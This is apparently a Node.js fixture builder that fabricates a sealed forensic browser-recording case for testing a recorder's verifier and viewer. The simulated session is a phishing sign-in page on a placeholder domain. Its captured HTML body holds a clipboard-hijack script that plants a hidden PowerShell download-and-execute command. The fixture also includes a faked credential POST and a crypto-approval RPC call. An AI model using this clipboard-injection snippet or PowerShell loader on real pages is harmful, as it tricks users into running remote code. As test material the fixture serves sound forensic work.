'use strict';
/**
 * Builds a deterministic, realistic sealed case without Electron so that the verifier,
 * the viewer and packaging can be tested in plain Node. Returns paths plus the manifest.
 */
const fs = require('node:fs');
const path = require('node:path');
const zlib = require('node:zlib');
const { spawnSync } = require('node:child_process');
const { CaseManager } = require('../lib/case-manager');
const { VideoTrackManager } = require('../lib/video-track-manager');

function crc32(buffer) { let c; const table = []; for (let n = 0; n < 256; n++) { c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; table[n] = c >>> 0; } let crc = 0xffffffff; for (const byte of buffer) crc = table[(crc ^ byte) & 0xff] ^ (crc >>> 8); return (crc ^ 0xffffffff) >>> 0; }
function chunk(type, data) { const length = Buffer.alloc(4); length.writeUInt32BE(data.length); const typed = Buffer.concat([Buffer.from(type, 'ascii'), data]); const crc = Buffer.alloc(4); crc.writeUInt32BE(crc32(typed)); return Buffer.concat([length, typed, crc]); }
/** Minimal PNG encoder for fixture screenshots (solid colour with a diagonal stripe). */
function png(width, height, [r, g, b], stripe = [255, 255, 255]) {
  const raw = Buffer.alloc((width * 3 + 1) * height);
  for (let y = 0; y < height; y++) { raw[y * (width * 3 + 1)] = 0; for (let x = 0; x < width; x++) { const o = y * (width * 3 + 1) + 1 + x * 3; const on = Math.abs(x - y) % 40 < 4; raw[o] = on ? stripe[0] : r; raw[o + 1] = on ? stripe[1] : g; raw[o + 2] = on ? stripe[2] : b; } }
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(width, 0); ihdr.writeUInt32BE(height, 4); ihdr[8] = 8; ihdr[9] = 2; ihdr[10] = 0; ihdr[11] = 0; ihdr[12] = 0;
  return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', ihdr), chunk('IDAT', zlib.deflateSync(raw)), chunk('IEND', Buffer.alloc(0))]);
}

function makeWebm(outputPath, seconds = 3, fps = 10) {
  let ffmpeg; try { ffmpeg = require('ffmpeg-static'); } catch (_) { return false; }
  const run = spawnSync(ffmpeg, ['-y', '-f', 'lavfi', '-i', `testsrc=size=640x400:rate=${fps}`, '-t', String(seconds), '-c:v', 'libvpx-vp9', '-deadline', 'realtime', '-cpu-used', '8', '-crf', '40', '-b:v', '0', outputPath], { stdio: 'ignore', timeout: 60000 });
  return run.status === 0 && fs.existsSync(outputPath);
}

async function buildFixtureCase({ rootDir, withVideo = true, unsealed = false, frames = 30, fps = 10, pdfPrinter = null } = {}) {
  const profile = { id: 'windows-chrome', label: 'Windows 11 · Chrome', userAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36', platform: 'Windows', locale: 'en-US', timezone: 'UTC', viewport: { width: 1440, height: 900, deviceScaleFactor: 1, mobile: false, touch: false }, fidelity: 'emulation', runtime: { app: 'Forensic Web Recorder', app_version: 'fixture', electron: 'fixture', chromium: 'fixture', platform: process.platform, architecture: process.arch, engine: 'Chromium/Electron' } };
  const manager = new CaseManager({ rootDir, profile, mode: 'full', originalUrl: 'https://login-example.invalid/start', policy: { response_bodies: 'all-up-to-50MiB', clipboard_plaintext: false, audio: false } });
  const health = manager.health;
  const video = new VideoTrackManager({ targetFps: fps, clock: manager.clock });
  const ev = (type, data) => manager.addEvent(type, data);
  const W = 'WIN-main'; const A = 'TAB-a1'; const B = 'TAB-b2'; const C = 'TAB-c3';
  for (const [id, description, scope] of [['cdp.network', 'Chrome DevTools Protocol network events', 'per-target'], ['cdp.console', 'Runtime console and Log entries', 'per-target'], ['netlog', 'Chromium NetLog', 'process-wide'], ['page.interactions', 'Page preload interaction hooks', 'per-document'], ['page.clipboard', 'Clipboard API hooks', 'per-document'], ['video.window-main', 'Application window video', 'window'], ['downloads', 'Session download items', 'session'], ['screenshots', 'Event-triggered screenshots', 'per-tab']]) health.declare(id, { description, scope });
  ev('capture-policy', { mode: 'full', response_body_policy: 'all-cdp-visible-responses-up-to-50MiB', request_body_policy: 'best-effort-cdp-text-up-to-20MiB', clipboard_plaintext_retained: false, audio: 'disabled', visual_scope: 'recorder-application-windows' });
  ev('session-start', { original_url: 'https://login-example.invalid/start', profile_id: profile.id, mode: 'full', partition: 'fwr-fixture' });
  ev('window-registered', { window_id: W, window_kind: 'main', native_window_id: 1, title: 'Forensic Web Recorder' });
  health.setSource('netlog', 'captured', 'everything-mode');
  health.setSource('cdp.network', 'captured', 'all-targets-attached');
  health.setSource('cdp.console', 'captured');
  health.setSource('page.interactions', 'captured');
  health.setSource('page.clipboard', 'redacted', 'plaintext-retention-disabled-by-policy');
  health.setSource('screenshots', 'captured');
  health.setSource('downloads', 'captured');
  ev('tab-created', { tab_id: A, window_id: W, opener_tab_id: null, url: 'https://login-example.invalid/start', disposition: 'initial' });
  ev('tab-registered', { tab_id: A, window_id: W, web_contents_id: 7, url: 'https://login-example.invalid/start' });
  ev('debugger-attached', { tab_id: A, window_id: W, web_contents_id: 7 });
  if (withVideo) { video.startTrack({ windowId: W, sourceId: 'window:1:0', sourceKind: 'sampled-capture-page', width: 640, height: 400, codec: 'vp9', targetFps: fps, windowKind: 'main', label: 'Forensic Web Recorder' }); ev('video-track-start', { window_id: W, track_id: 'VT-001', source_kind: 'sampled-capture-page', requested_fps: fps, width: 640, height: 400 }); health.setSource('video.window-main', 'captured', 'sampled-capture-page'); }
  const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
  const frameEvery = Math.max(1, Math.round(1000 / fps));
  let frameTimer = null;
  if (withVideo) { let index = 0; frameTimer = setInterval(() => { if (index >= frames) return; video.recordFrame(W, { mediaTimeMs: index * frameEvery, capturedAtMs: Date.now() }); index += 1; }, frameEvery); }
  await sleep(frameEvery * 2);
  ev('page-load-start', { tab_id: A, window_id: W, page_url: 'https://login-example.invalid/start' });
  ev('network-request', { tab_id: A, window_id: W, target_id: '7', target_type: 'page', target_session_id: null, request_id: 'R1', url: 'https://login-example.invalid/start', method: 'GET', resource_type: 'Document', request_headers: { Accept: 'text/html', 'User-Agent': profile.userAgent }, has_post_data: false, upload_body_status: 'no-request-body-observed', initiator: { type: 'other' } });
  health.increment('cdp.network', 'requests');
  ev('network-request', { tab_id: A, window_id: W, target_id: '7', target_type: 'page', request_id: 'R1', url: 'https://login-example.invalid/landing?via=redirect', method: 'GET', resource_type: 'Document', request_headers: { Accept: 'text/html' }, redirect_response: { status: 302, url: 'https://login-example.invalid/start', headers: { location: '/landing?via=redirect' } } });
  ev('network-response', { tab_id: A, window_id: W, target_id: '7', request_id: 'R1', url: 'https://login-example.invalid/landing?via=redirect', status: 200, mime_type: 'text/html', protocol: 'h2', response_headers: { 'content-type': 'text/html; charset=utf-8', server: 'fixture' }, remote_ip: '203.0.113.10', remote_port: 443, address_space: 'public', encoded_data_length: 1830 });
  health.increment('cdp.network', 'responses');
  const body = manager.addTextArtifact({ kind: 'response-body', name: 'landing.html.body', data: '<!doctype html><html><head><title>Sign in</title></head><body><form id="login" method="post" action="/auth"><input name="user"><input name="password" type="password"><button>Sign in</button></form><script>document.querySelector("#login").onsubmit=()=>navigator.clipboard.writeText("powershell -nop -w hidden -c iex (irm https://login-example.invalid/p)")</script></body></html>', mime: 'text/html', metadata: { tab_id: A, request_id: 'R1', source_url: 'https://login-example.invalid/landing?via=redirect' } });
  ev('response-body-captured', { tab_id: A, window_id: W, request_id: 'R1', artifact_id: body.artifact_id, sha256: body.sha256, byte_length: body.size, encoding: 'utf8' });
  ev('artifact-created', { tab_id: A, window_id: W, artifact_id: body.artifact_id, artifact_kind: 'response-body', sha256: body.sha256, size: body.size, request_id: 'R1', source_url: 'https://login-example.invalid/landing?via=redirect' });
  ev('network-complete', { tab_id: A, window_id: W, request_id: 'R1', encoded_data_length: 1830 });
  ev('did-navigate', { tab_id: A, window_id: W, url: 'https://login-example.invalid/landing?via=redirect', http_response_code: 200, http_status_text: 'OK' });
  ev('page-navigation', { tab_id: A, window_id: W, frame_id: 'F1', url: 'https://login-example.invalid/landing?via=redirect', security_origin: 'https://login-example.invalid', reason: 'navigation' });
  ev('page-title', { tab_id: A, window_id: W, page_url: 'https://login-example.invalid/landing?via=redirect', title: 'Sign in' });
  ev('network-request', { tab_id: A, window_id: W, target_id: '7', request_id: 'R2', url: 'https://cdn.example.invalid/app.js', method: 'GET', resource_type: 'Script', request_headers: {}, has_post_data: false, upload_body_status: 'no-request-body-observed', initiator: { type: 'parser', url: 'https://login-example.invalid/landing?via=redirect' } });
  ev('network-response', { tab_id: A, window_id: W, target_id: '7', request_id: 'R2', url: 'https://cdn.example.invalid/app.js', status: 200, mime_type: 'application/javascript', protocol: 'h2', response_headers: { 'content-type': 'application/javascript' }, remote_ip: '198.51.100.7', address_space: 'public', encoded_data_length: 48211 });
  ev('response-body-unavailable', { tab_id: A, window_id: W, request_id: 'R2', reason: 'CDP-body-read-failed-or-buffer-evicted' });
  health.increment('cdp.network', 'bodies-unavailable');
  health.issue('cdp.network', 'Response body evicted before retrieval', { request_id: 'R2', tab_id: A });
  ev('network-complete', { tab_id: A, window_id: W, request_id: 'R2', encoded_data_length: 48211 });
  ev('console', { tab_id: A, window_id: W, page_url: 'https://login-example.invalid/landing?via=redirect', level: 'warning', args: [{ type: 'string', value: 'Mixed content warning: http://tracker.example.invalid/pixel.gif' }], timestamp_browser: 1.1 });
  ev('page-load-stop', { tab_id: A, window_id: W, page_url: 'https://login-example.invalid/landing?via=redirect' });
  const dom = manager.addTextArtifact({ kind: 'dom', name: 'load.html', data: '<html><head><title>Sign in</title></head><body><form id="login"><input name="user"><input name="password" type="password"></form></body></html>', mime: 'text/html', metadata: { tab_id: A, page_url: 'https://login-example.invalid/landing?via=redirect', reason: 'load' } });
  ev('dom-snapshot', { tab_id: A, window_id: W, page_url: 'https://login-example.invalid/landing?via=redirect', reason: 'load', artifact_id: dom.artifact_id, sha256: dom.sha256, size: dom.size });
  const shot1 = manager.addArtifact({ kind: 'screenshot', name: 'load.png', data: png(640, 400, [16, 28, 45]), mime: 'image/png', metadata: { tab_id: A, page_url: 'https://login-example.invalid/landing?via=redirect', reason: 'load' } });
  ev('screenshot', { tab_id: A, window_id: W, page_url: 'https://login-example.invalid/landing?via=redirect', reason: 'load', artifact_id: shot1.artifact_id, sha256: shot1.sha256, size: shot1.size });
  health.increment('screenshots', 'captured');
  ev('capability-call', { tab_id: A, window_id: W, page_url: 'https://login-example.invalid/landing?via=redirect', capability: 'permission-state', name: 'clipboard-write', state: 'granted' });
  await sleep(frameEvery * 3);
  ev('pointerdown', { tab_id: A, window_id: W, action_id: 'ACT-0001', page_url: 'https://login-example.invalid/landing?via=redirect', button: 0, x: 410, y: 332, modifiers: { alt: false, ctrl: false, meta: false, shift: false }, target: { tag: 'INPUT', selector: 'input[name=user]', text: '' } });
  ev('input', { tab_id: A, window_id: W, action_id: 'ACT-0002', page_url: 'https://login-example.invalid/landing?via=redirect', target: { tag: 'INPUT', selector: 'input[name=user]' }, field: { name: 'user', type: 'text', value_length: 16, value_hash: 'f0e1', sensitive: false, value: 'victim@corp.test' } });
  ev('input', { tab_id: A, window_id: W, action_id: 'ACT-0003', page_url: 'https://login-example.invalid/landing?via=redirect', target: { tag: 'INPUT', selector: 'input[name=password]' }, field: { name: 'password', type: 'password', value_length: 12, value_hash: 'a1b2', sensitive: true, redaction: 'credential-like-field' } });
  ev('keydown', { tab_id: A, window_id: W, action_id: 'ACT-0004', page_url: 'https://login-example.invalid/landing?via=redirect', key: '[REDACTED]', code: 'KeyA', target: { tag: 'INPUT', selector: 'input[name=password]' } });
  ev('submit', { tab_id: A, window_id: W, action_id: 'ACT-0005', page_url: 'https://login-example.invalid/landing?via=redirect', target: { tag: 'FORM', selector: 'form#login' }, field: { name: undefined } });
  ev('clipboard-write-attempt', { tab_id: A, window_id: W, action_id: 'ACT-0005', page_url: 'https://login-example.invalid/landing?via=redirect', method: 'navigator.clipboard.writeText', operation: 'write', phase: 'attempt', content_length: 68, content_hash: '9c1e', classification: 'powershell-like', plaintext_retained: false, redaction_reason: 'policy-clipboard-plaintext-disabled' });
  ev('clipboard-write-result', { tab_id: A, window_id: W, action_id: 'ACT-0005', page_url: 'https://login-example.invalid/landing?via=redirect', method: 'navigator.clipboard.writeText', operation: 'write', phase: 'result', outcome: 'success', content_length: 68, content_hash: '9c1e', plaintext_retained: false });
  health.increment('page.clipboard', 'write-attempts');
  const shot2 = manager.addArtifact({ kind: 'screenshot', name: 'submit.png', data: png(640, 400, [88, 28, 44]), mime: 'image/png', metadata: { tab_id: A, page_url: 'https://login-example.invalid/landing?via=redirect', reason: 'submit' } });
  ev('screenshot', { tab_id: A, window_id: W, page_url: 'https://login-example.invalid/landing?via=redirect', reason: 'submit', artifact_id: shot2.artifact_id, sha256: shot2.sha256, size: shot2.size });
  ev('network-request', { tab_id: A, window_id: W, target_id: '7', request_id: 'R3', url: 'https://login-example.invalid/auth', method: 'POST', resource_type: 'Document', request_headers: { 'content-type': 'application/x-www-form-urlencoded' }, has_post_data: true, post_data: 'user=victim%40corp.test&password=%5BREDACTED%5D', upload_body_status: 'captured-text', initiator: { type: 'other' } });
  ev('network-response', { tab_id: A, window_id: W, target_id: '7', request_id: 'R3', url: 'https://login-example.invalid/auth', status: 302, mime_type: 'text/html', protocol: 'h2', response_headers: { location: 'https://login-example.invalid/done' }, remote_ip: '203.0.113.10', address_space: 'public', encoded_data_length: 220 });
  ev('network-complete', { tab_id: A, window_id: W, request_id: 'R3', encoded_data_length: 220 });
  await sleep(frameEvery * 2);
  ev('click', { tab_id: A, window_id: W, action_id: 'ACT-0006', page_url: 'https://login-example.invalid/done', button: 0, x: 220, y: 140, modifiers: { alt: false, ctrl: false, meta: false, shift: false }, target: { tag: 'A', selector: 'a#invoice', text: 'Download invoice', attributes: { href: '/invoice' } } });
  ev('popup-request', { tab_id: A, window_id: W, popup_id: 'POP-0001', opener_tab_id: A, opener_window_id: W, popup_url: 'https://login-example.invalid/invoice', frame_name: '_blank', disposition: 'foreground-tab', referrer: 'https://login-example.invalid/done', post_body_present: false, post_body_size: 0, user_gesture: true, relation_confidence: 'derived', trigger_action_id: 'ACT-0006', relation_evidence: 'page-open-within-2500ms-of-click', routing: 'recorder-tab' });
  ev('tab-created', { tab_id: B, window_id: W, opener_tab_id: A, popup_id: 'POP-0001', url: 'https://login-example.invalid/invoice', popup: true, disposition: 'foreground-tab', frame_name: '_blank' });
  ev('tab-registered', { tab_id: B, window_id: W, web_contents_id: 9, opener_tab_id: A, popup_id: 'POP-0001', url: 'about:blank' });
  ev('popup-bound', { tab_id: B, window_id: W, popup_id: 'POP-0001', opener_tab_id: A, destination_tab_id: B, destination_window_id: W, relation_confidence: 'derived', trigger_action_id: 'ACT-0006' });
  ev('network-request', { tab_id: B, window_id: W, target_id: '9', request_id: 'R1', url: 'https://login-example.invalid/invoice', method: 'GET', resource_type: 'Document', request_headers: { Referer: 'https://login-example.invalid/done' }, has_post_data: false, upload_body_status: 'no-request-body-observed', initiator: { type: 'other' } });
  ev('network-response', { tab_id: B, window_id: W, target_id: '9', request_id: 'R1', url: 'https://login-example.invalid/invoice', status: 200, mime_type: 'application/pdf', protocol: 'h2', response_headers: { 'content-type': 'application/pdf', 'content-disposition': 'attachment; filename="invoice.pdf"' }, remote_ip: '203.0.113.10', address_space: 'public', encoded_data_length: 5120 });
  ev('download-start', { tab_id: B, window_id: W, download_id: 'DL-0001', url: 'https://login-example.invalid/invoice', filename: 'invoice.pdf', mime_type: 'application/pdf', total_bytes: 5120, suggested_filename: 'invoice.pdf', initiating_request_id: 'R1' });
  ev('download-progress', { tab_id: B, window_id: W, download_id: 'DL-0001', state: 'progressing', received_bytes: 5120, total_bytes: 5120 });
  const pdf = manager.addArtifact({ kind: 'download', name: 'invoice.pdf', data: Buffer.from('%PDF-1.4\n% fixture invoice\n%%EOF\n'), mime: 'application/pdf', metadata: { tab_id: B, source_url: 'https://login-example.invalid/invoice', download_id: 'DL-0001' } });
  ev('download-complete', { tab_id: B, window_id: W, download_id: 'DL-0001', state: 'completed', filename: 'invoice.pdf', received_bytes: 5120, artifact_id: pdf.artifact_id, sha256: pdf.sha256, size: pdf.size, artifact_status: 'captured' });
  ev('artifact-created', { tab_id: B, window_id: W, artifact_id: pdf.artifact_id, artifact_kind: 'download', sha256: pdf.sha256, size: pdf.size, download_id: 'DL-0001', source_url: 'https://login-example.invalid/invoice' });
  health.increment('downloads', 'completed');
  ev('popup-navigated', { tab_id: B, window_id: W, popup_id: 'POP-0001', url: 'https://login-example.invalid/invoice' });
  ev('page-title', { tab_id: B, window_id: W, page_url: 'https://login-example.invalid/invoice', title: 'invoice.pdf' });
  const shot3 = manager.addArtifact({ kind: 'screenshot', name: 'popup.png', data: png(640, 400, [20, 60, 70]), mime: 'image/png', metadata: { tab_id: B, page_url: 'https://login-example.invalid/invoice', reason: 'load' } });
  ev('screenshot', { tab_id: B, window_id: W, page_url: 'https://login-example.invalid/invoice', reason: 'load', artifact_id: shot3.artifact_id, sha256: shot3.sha256, size: shot3.size });
  ev('websocket-open', { tab_id: A, window_id: W, target_id: '7', request_id: 'WS1', url: 'wss://login-example.invalid/sockjs/websocket', initiator: { type: 'script' } });
  ev('websocket-handshake-response', { tab_id: A, window_id: W, request_id: 'WS1', status: 101, headers: { upgrade: 'websocket' } });
  const ddpFrame = ev('websocket-frame-received', { tab_id: A, window_id: W, request_id: 'WS1', opcode: 1, mask: false, payload_encoding: 'utf8-text', payload_length: 44, payload: 'a["{\\"msg\\":\\"connected\\",\\"session\\":\\"abc\\"}"]' });
  ev('protocol-message', { tab_id: A, window_id: W, request_id: 'WS1', transport: 'websocket', direction: 'received', protocol: 'meteor-ddp', decoder: 'json-best-effort', decoder_version: '1.0.0', message_type: 'connected', session: 'abc', raw_message: { msg: 'connected', session: 'abc' }, derived: true, raw_event_id: ddpFrame?.event_id });
  ev('websocket-frame-sent', { tab_id: A, window_id: W, request_id: 'WS1', opcode: 1, mask: true, payload_encoding: 'utf8-text', payload_length: 18, payload: '{"msg":"ping"}' });
  ev('permission-request', { tab_id: A, window_id: W, page_url: 'https://login-example.invalid/done', origin: 'https://login-example.invalid', permission: 'notifications', decision: 'denied-by-default' });
  ev('context-menu-opened', { tab_id: A, window_id: W, menu_id: 'MENU-0001', action_id: 'ACT-0007', page_url: 'https://login-example.invalid/done', frame_url: 'https://login-example.invalid/done', x: 300, y: 210, menu_source_type: 'mouse', context_kind: 'link', link_url: 'https://login-example.invalid/terms', selection_text: '', edit_flags: { can_copy: true, can_paste: false }, capability_status: 'captured' });
  ev('context-menu-command', { tab_id: A, window_id: W, menu_id: 'MENU-0001', action_id: 'ACT-0008', command_id: 'open-link-background-tab', outcome: 'success', destination_tab_id: C, destination_window_id: W });
  ev('popup-request', { tab_id: A, window_id: W, popup_id: 'POP-0002', opener_tab_id: A, opener_window_id: W, popup_url: 'https://login-example.invalid/terms', frame_name: '', disposition: 'background-tab', relation_confidence: 'direct', trigger_action_id: 'ACT-0008', relation_evidence: 'recorder-issued-command', routing: 'recorder-tab', origin: 'recorder' });
  ev('tab-created', { tab_id: C, window_id: W, opener_tab_id: A, popup_id: 'POP-0002', url: 'https://login-example.invalid/terms', popup: true, disposition: 'background-tab' });
  ev('tab-registered', { tab_id: C, window_id: W, web_contents_id: 11, opener_tab_id: A, popup_id: 'POP-0002', url: 'about:blank' });
  ev('popup-bound', { tab_id: C, window_id: W, popup_id: 'POP-0002', opener_tab_id: A, destination_tab_id: C, destination_window_id: W, relation_confidence: 'direct', trigger_action_id: 'ACT-0008' });
  ev('network-request', { tab_id: C, window_id: W, target_id: '11', request_id: 'R1', url: 'https://login-example.invalid/terms', method: 'GET', resource_type: 'Document', request_headers: {}, has_post_data: false, upload_body_status: 'no-request-body-observed' });
  ev('network-failed', { tab_id: C, window_id: W, target_id: '11', request_id: 'R1', error_text: 'net::ERR_NAME_NOT_RESOLVED', canceled: false });
  ev('did-fail-load', { tab_id: C, window_id: W, url: 'https://login-example.invalid/terms', error_code: -105, error_description: 'ERR_NAME_NOT_RESOLVED', is_main_frame: true });
  ev('page-title', { tab_id: C, window_id: W, page_url: 'https://login-example.invalid/terms', title: 'Terms' });
  ev('page-title', { tab_id: A, window_id: W, page_url: 'https://login-example.invalid/landing?via=redirect', title: 'Sign in to your account' });
  ev('network-request', { tab_id: A, window_id: W, target_id: '7', request_id: 'R5', url: 'https://aadcdn.msftauth.net/shared/1.0/content/js/ConvergedLogin_PCore.js', method: 'GET', resource_type: 'Script', request_headers: { Referer: 'https://login-example.invalid/landing?via=redirect', 'Sec-Fetch-Site': 'cross-site', 'Sec-Fetch-Mode': 'no-cors', 'Sec-Fetch-Dest': 'script' }, has_post_data: false, upload_body_status: 'no-request-body-observed', initiator: { type: 'parser' } });
  ev('network-response', { tab_id: A, window_id: W, target_id: '7', request_id: 'R5', url: 'https://aadcdn.msftauth.net/shared/1.0/content/js/ConvergedLogin_PCore.js', status: 200, mime_type: 'application/javascript', protocol: 'h2', response_headers: { 'content-type': 'application/javascript', server: 'ECAcc (fixture)', 'last-modified': 'Mon, 27 Oct 2026 09:12:00 GMT', date: 'Wed, 05 Nov 2026 00:00:00 GMT', 'cache-control': 'public, max-age=31536000', etag: '"1e240-bc53-65eced6c87800"' }, remote_ip: '198.51.100.44', address_space: 'public', encoded_data_length: 211000, security_details: { protocol: 'TLS 1.3', issuer: 'Microsoft Azure RSA TLS Issuing CA 04', subject_name: 'aadcdn.msftauth.net', valid_from: 1750000000, valid_to: 1780000000 } });
  ev('network-response', { tab_id: A, window_id: W, target_id: '7', request_id: 'R6', url: 'https://login-example.invalid/common/GetCredentialType', status: 200, mime_type: 'application/json', protocol: 'h2', response_headers: { 'content-type': 'application/json', server: 'nginx/1.24.0', date: 'Wed, 05 Nov 2026 00:00:01 GMT', 'set-cookie': 'ESTSSC=00; Path=/; SameSite=None', 'last-modified': 'Tue, 04 Nov 2026 22:00:00 GMT' }, remote_ip: '203.0.113.10', address_space: 'public', encoded_data_length: 420, security_details: { protocol: 'TLS 1.3', issuer: "Let's Encrypt R11", subject_name: 'login-example.invalid', valid_from: 1762000000, valid_to: 1769800000 } });
  ev('network-request', { tab_id: A, window_id: W, target_id: '7', request_id: 'R7', url: 'https://rpc.chain-fixture.invalid/', method: 'POST', resource_type: 'Fetch', request_headers: { 'content-type': 'application/json' }, has_post_data: true, post_data: '{"jsonrpc":"2.0","id":42,"method":"eth_sendTransaction","params":[{"from":"0x1111","to":"0x2222","value":"0x2386f26fc10000","data":"0x095ea7b3000000000000000000000000dead","chainId":"0x1"}]}', upload_body_status: 'captured-text', initiator: { type: 'script' } });
  ev('network-response', { tab_id: A, window_id: W, target_id: '7', request_id: 'R7', url: 'https://rpc.chain-fixture.invalid/', status: 200, mime_type: 'application/json', protocol: 'h2', response_headers: { 'content-type': 'application/json' }, remote_ip: '203.0.113.77', address_space: 'public', encoded_data_length: 90 });
  ev('tab-close', { tab_id: B, window_id: W, page_url: 'https://login-example.invalid/invoice', opener_tab_id: A, close_reason: 'analyst' });
  ev('render-process-gone', { tab_id: C, window_id: W, page_url: 'https://login-example.invalid/terms', reason: 'crashed', exit_code: 5 });
  health.issue('cdp.network', 'Renderer process crashed; later events for this tab may be missing', { tab_id: C });
  await sleep(frameEvery * (frames + 2));
  if (frameTimer) clearInterval(frameTimer);
  const videoTracks = [];
  if (withVideo) {
    const videoPath = path.join(rootDir, `${manager.caseId}-main.webm`);
    const made = makeWebm(videoPath, Math.max(1, Math.ceil(frames / fps)), fps);
    const summary = video.stopTrack(W, 'finish');
    let artifact = null; let indexArtifact = null;
    if (made) {
      artifact = manager.importFileArtifact({ kind: 'video', name: 'window-main.webm', sourcePath: videoPath, mime: 'video/webm', metadata: { window_id: W, track_id: summary.track_id, source_kind: summary.source_kind } });
      indexArtifact = manager.addTextArtifact({ kind: 'video-frame-index', name: 'window-main.frames.json', data: JSON.stringify(video.frameIndex(W)), mime: 'application/json', metadata: { window_id: W, track_id: summary.track_id } });
      ev('video-frame-index', { window_id: W, track_id: summary.track_id, frame_count: summary.frame_count, artifact_id: indexArtifact.artifact_id, sha256: indexArtifact.sha256, size: indexArtifact.size });
      ev('video-track-stop', { window_id: W, track_id: summary.track_id, reason: 'finish', status: summary.status, frame_count: summary.frame_count, observed_fps: summary.observed_fps, artifact_id: artifact.artifact_id, sha256: artifact.sha256, size: artifact.size });
      videoTracks.push({ ...summary, artifact_id: artifact.artifact_id, artifact_path: artifact.path, sha256: artifact.sha256, size: artifact.size, frame_index_artifact_id: indexArtifact.artifact_id, frame_index_path: indexArtifact.path });
    } else {
      ev('video-track-unavailable', { window_id: W, track_id: summary.track_id, reason: 'ffmpeg-unavailable-in-fixture' });
      health.setSource('video.window-main', 'unavailable', 'ffmpeg-unavailable-in-fixture');
      videoTracks.push({ ...summary, status: 'unavailable', reason: 'ffmpeg-unavailable-in-fixture' });
    }
  } else { health.setSource('video.window-main', 'unavailable', 'fixture-without-video'); }
  if (unsealed) { ev('session-finish-requested', { note: 'fixture left unsealed on purpose' }); return { caseId: manager.caseId, caseDir: manager.caseDir, manager, sealed: false }; }
  ev('session-finish', { open_tabs: 2 });
  const browser = { windows: [{ window_id: W, kind: 'main', native_window_id: 1, title: 'Forensic Web Recorder', tab_ids: [A, C], closed_utc: null }], tabs: [{ tab_id: A, window_id: W, web_contents_id: 7, opener_tab_id: null, disposition: 'initial', url: 'https://login-example.invalid/done', title: 'Sign in' }, { tab_id: B, window_id: W, web_contents_id: 9, opener_tab_id: A, disposition: 'foreground-tab', popup_id: 'POP-0001', url: 'https://login-example.invalid/invoice', title: 'invoice.pdf', closed_utc: new Date().toISOString(), close_reason: 'analyst' }, { tab_id: C, window_id: W, web_contents_id: 11, opener_tab_id: A, disposition: 'background-tab', popup_id: 'POP-0002', url: 'https://login-example.invalid/terms', title: 'Terms' }], targets: [] };
  if (pdfPrinter) manager.pdfPrinter = pdfPrinter;
  const result = await manager.finish({ tabs: browser.tabs, windows: browser.windows, browser, video_tracks: videoTracks, finish_timings: { total_ms: 1 } });
  return { ...result, events: manager.events, artifacts: manager.artifacts, sealed: true };
}

module.exports = { buildFixtureCase, png, makeWebm };

if (require.main === module) {
  const os = require('node:os');
  const root = process.argv[2] || fs.mkdtempSync(path.join(os.tmpdir(), 'fwr-fixture-'));
  fs.mkdirSync(root, { recursive: true });
  buildFixtureCase({ rootDir: root }).then((result) => { console.log(JSON.stringify({ ok: true, caseDir: result.caseDir, zipPath: result.zipPath })); }).catch((error) => { console.error(error.stack || error); process.exit(1); });
}
